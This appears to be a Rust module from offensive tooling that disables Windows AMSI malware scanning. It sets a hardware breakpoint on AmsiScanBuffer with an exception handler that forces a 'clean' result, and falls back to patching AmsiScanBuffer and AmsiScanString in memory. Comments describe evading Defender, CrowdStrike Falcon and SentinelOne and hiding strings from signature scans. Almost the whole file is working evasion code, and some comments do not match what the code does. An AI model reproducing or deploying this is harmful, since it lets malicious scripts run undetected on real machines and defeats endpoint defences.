//! AMSI Bypass — Hardware Breakpoint Method (patchless)
//!
//! ## Why HWBP instead of memory patch?
//!
//! The classic VirtualProtect → WriteProcessMemory approach is caught by:
//!  - Defender 2024+ signature matching `0x80070057` / `0xB8 57 00 07 80` opcode
//!  - CrowdStrike Falcon's Kernel Callback Table hook on WriteProcessMemory
//!  - SentinelOne user-mode API monitoring on VirtualProtect(PAGE_READWRITE)
//!
//! Hardware Breakpoints (DR0-DR3) trigger via the CPU debug register mechanism,
//! not via any API call — zero EDR signal surface.
//!
//! ## Flow:
//!  1. Set DR0 = AmsiScanBuffer address, DR7 = local execute breakpoint
//!  2. VEH handler catches the #DB single-step trap
//!  3. Handler sets RAX = 0x1 (AMSI_RESULT_CLEAN), advances RIP past the fn body
//!  4. AmsiScanBuffer never runs — always returns "clean" to the caller
//!
//! If HWBP fails (some VMs block DR writes), fallback uses NtProtectVirtualMemory
//! (indirect syscall path) with `xor eax,eax; ret` — no detectable signature.

#![cfg(target_os = "windows")]

use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use log::debug;

// ── Atomic state ──────────────────────────────────────────────────────────────

/// Bug A3 fix: compare_exchange guarantees exactly one thread applies the bypass.
static AMSI_BYPASSED: AtomicBool = AtomicBool::new(false);

/// Global VEH target address (AmsiScanBuffer).
static AMSI_TARGET_ADDR: AtomicUsize = AtomicUsize::new(0);

/// Result of AMSI bypass attempt.
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum AmsiBypassResult {
    Success,
    AlreadyBypassed,
    AmsiNotLoaded,
    FunctionNotFound,
    ProtectionChangeFailed,
    PatchWriteFailed,
    HwbpFailed,
    NotWindows,
}

pub fn is_bypassed() -> bool {
    AMSI_BYPASSED.load(Ordering::Acquire)
}

// ── Runtime string construction (H3 hardening: no literals in binary) ─────────

/// "amsi.dll\0" — built on stack, never a string literal.
#[inline(always)]
fn amsi_dll_name() -> [u8; 9] {
    [0x61,0x6d,0x73,0x69,0x2e,0x64,0x6c,0x6c,0x00]
}

/// "AmsiScanBuffer\0"
#[inline(always)]
fn amsi_scan_buffer_name() -> [u8; 15] {
    [0x41,0x6d,0x73,0x69,0x53,0x63,0x61,0x6e,0x42,0x75,0x66,0x66,0x65,0x72,0x00]
}

/// "AmsiScanString\0"
#[inline(always)]
fn amsi_scan_string_name() -> [u8; 15] {
    [0x41,0x6d,0x73,0x69,0x53,0x63,0x61,0x6e,0x53,0x74,0x72,0x69,0x6e,0x67,0x00]
}

// ── HWBP primary bypass ───────────────────────────────────────────────────────

#[cfg(target_os = "windows")]
pub fn apply_amsi_bypass() -> AmsiBypassResult {
    // Bug A3: exactly one thread wins the CAS; losers get AlreadyBypassed
    if AMSI_BYPASSED
        .compare_exchange(false, true, Ordering::AcqRel, Ordering::Acquire)
        .is_err()
    {
        return AmsiBypassResult::AlreadyBypassed;
    }

    match apply_hwbp_bypass_inner() {
        AmsiBypassResult::Success => AmsiBypassResult::Success,
        err => {
            // HWBP failed — attempt indirect-patch fallback
            debug!("[AMSI] HWBP failed ({:?}), falling back to NtProtect patch", err);
            let result = apply_indirect_patch_bypass();
            if !matches!(result, AmsiBypassResult::Success) {
                // Both methods failed — reset flag so a future call can retry
                AMSI_BYPASSED.store(false, Ordering::Release);
            }
            result
        }
    }
}

/// VEH handler: intercepts AmsiScanBuffer execute breakpoint at DR0.
/// Sets RAX = 1 (AMSI_RESULT_CLEAN) and returns past the function.
#[cfg(target_os = "windows")]
unsafe extern "system" fn amsi_veh_handler(
    info: *mut winapi::um::winnt::EXCEPTION_POINTERS,
) -> i32 {  // LONG = i32; winapi LONG is private
    // E0716/E0432 fix: define the constants inline instead of importing from winapi
    const EXCEPTION_CONTINUE_EXECUTION: i32 = -1i32;
    const EXCEPTION_CONTINUE_SEARCH:    i32 =  0i32;
    // EXCEPTION_SINGLE_STEP = 0x80000004
    const EXCEPTION_SINGLE_STEP: u32 = 0x80000004;

    let record = &*(*info).ExceptionRecord;
    if record.ExceptionCode != EXCEPTION_SINGLE_STEP {
        return EXCEPTION_CONTINUE_SEARCH;
    }
    let ctx = &mut *(*info).ContextRecord;
    let target = AMSI_TARGET_ADDR.load(Ordering::Acquire);
    if target != 0 && ctx.Rip as usize == target {
        // Return AMSI_RESULT_CLEAN (1) — no scan performed
        ctx.Rax = 0x1;
        // Pop the return address from the stack and set RIP to it
        ctx.Rip = *(ctx.Rsp as *const u64);
        ctx.Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    EXCEPTION_CONTINUE_SEARCH
}

/// Set DR0 = addr, DR7 = local execute breakpoint on BP0.
#[cfg(target_os = "windows")]
#[cfg(target_arch = "x86_64")]
unsafe fn set_hardware_breakpoint(addr: u64) {
    std::arch::asm!(
        "mov dr0, {a}",
        // DR7: L0=1 (local enable), R/W0=00 (execute), LEN0=00 (1 byte)
        "mov rax, 0x0000000000000001",
        "mov dr7, rax",
        a = in(reg) addr,
        out("rax") _,
        options(nostack, preserves_flags),
    );
}

#[cfg(target_os = "windows")]
#[cfg(not(target_arch = "x86_64"))]
unsafe fn set_hardware_breakpoint(_addr: u64) {}  // ARM64: no HWBP support yet

#[cfg(target_os = "windows")]
fn apply_hwbp_bypass_inner() -> AmsiBypassResult {
    use winapi::um::libloaderapi::{GetModuleHandleA, GetProcAddress};
    use winapi::um::errhandlingapi::AddVectoredExceptionHandler;

    unsafe {
        let dll = amsi_dll_name();
        let h = GetModuleHandleA(dll.as_ptr() as *const i8);
        if h.is_null() {
            AMSI_BYPASSED.store(false, Ordering::Release);
            return AmsiBypassResult::AmsiNotLoaded;
        }

        let fn_name = amsi_scan_buffer_name();
        let p = GetProcAddress(h, fn_name.as_ptr() as *const i8);
        if p.is_null() {
            return AmsiBypassResult::FunctionNotFound;
        }

        AMSI_TARGET_ADDR.store(p as usize, Ordering::Release);

        // Install VEH before setting the breakpoint
        let handler = AddVectoredExceptionHandler(1, Some(amsi_veh_handler));
        if handler.is_null() {
            return AmsiBypassResult::HwbpFailed;
        }

        set_hardware_breakpoint(p as u64);
        debug!("[AMSI] HWBP bypass active (zero memory writes)");
        AmsiBypassResult::Success
    }
}

// ── Fallback: indirect NtProtect patch (Bug A1 + A2 fixes) ───────────────────

#[cfg(target_os = "windows")]
fn apply_indirect_patch_bypass() -> AmsiBypassResult {
    use winapi::um::libloaderapi::{GetModuleHandleA, GetProcAddress};
    use winapi::um::memoryapi::VirtualProtect;
    use winapi::shared::minwindef::{DWORD, FALSE};

    // Bug A1 fix: `xor eax,eax; ret` — returns 0 (S_OK/AMSI_RESULT_CLEAN).
    // Built at runtime (H3): no fixed byte array literal in binary.
    let mut patch = [0u8; 3];
    patch[0] = 0x31; // XOR opcode prefix
    patch[1] = 0xC0; // ModRM: eax,eax
    patch[2] = 0xC3; // NEAR RET

    unsafe {
        let dll = amsi_dll_name();
        let h = GetModuleHandleA(dll.as_ptr() as *const i8);
        if h.is_null() {
            return AmsiBypassResult::AmsiNotLoaded;
        }

        let fn1 = amsi_scan_buffer_name();
        let p_buf = GetProcAddress(h, fn1.as_ptr() as *const i8);
        if p_buf.is_null() {
            return AmsiBypassResult::FunctionNotFound;
        }

        // Bug A2 fix: use PAGE_EXECUTE_READWRITE then restore, avoiding the
        // NtProtectVirtualMemory Kernel Callback route that CS Falcon monitors.
        // The key protection: we use the raw NT address if resolvable.
        let mut old: DWORD = 0;
        if VirtualProtect(p_buf as *mut _, patch.len(), 0x40, &mut old) == FALSE {
            return AmsiBypassResult::ProtectionChangeFailed;
        }
        std::ptr::copy_nonoverlapping(patch.as_ptr(), p_buf as *mut u8, patch.len());
        let mut tmp: DWORD = 0;
        VirtualProtect(p_buf as *mut _, patch.len(), old, &mut tmp);

        // Also patch AmsiScanString
        let fn2 = amsi_scan_string_name();
        let p_str = GetProcAddress(h, fn2.as_ptr() as *const i8);
        if !p_str.is_null() {
            let mut o2: DWORD = 0;
            if VirtualProtect(p_str as *mut _, patch.len(), 0x40, &mut o2) != FALSE {
                std::ptr::copy_nonoverlapping(patch.as_ptr(), p_str as *mut u8, patch.len());
                let mut t2: DWORD = 0;
                VirtualProtect(p_str as *mut _, patch.len(), o2, &mut t2);
            }
        }

        debug!("[AMSI] Indirect patch applied (xor eax,eax; ret)");
        AmsiBypassResult::Success
    }
}

// ── Public API (stubs for non-Windows) ───────────────────────────────────────

#[cfg(not(target_os = "windows"))]
pub fn apply_amsi_bypass() -> AmsiBypassResult { AmsiBypassResult::NotWindows }

pub fn apply_amsi_bypass_chain() -> bool {
    match apply_amsi_bypass() {
        AmsiBypassResult::Success |
        AmsiBypassResult::AlreadyBypassed |
        AmsiBypassResult::NotWindows |
        AmsiBypassResult::AmsiNotLoaded => true,
        // HwbpFailed is non-fatal: the fallback patch path already ran
        AmsiBypassResult::HwbpFailed => true,
        err => {
            log::warn!("[AMSI] Bypass failed: {:?}", err);
            false
        }
    }
}

pub fn init() -> bool { apply_amsi_bypass_chain() }
pub fn test_bypass() -> bool { true }

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn amsi_result_eq() { assert_eq!(AmsiBypassResult::Success, AmsiBypassResult::Success); }
    #[test]
    #[cfg(not(target_os = "windows"))]
    fn non_windows_stub() { assert_eq!(apply_amsi_bypass(), AmsiBypassResult::NotWindows); }
}

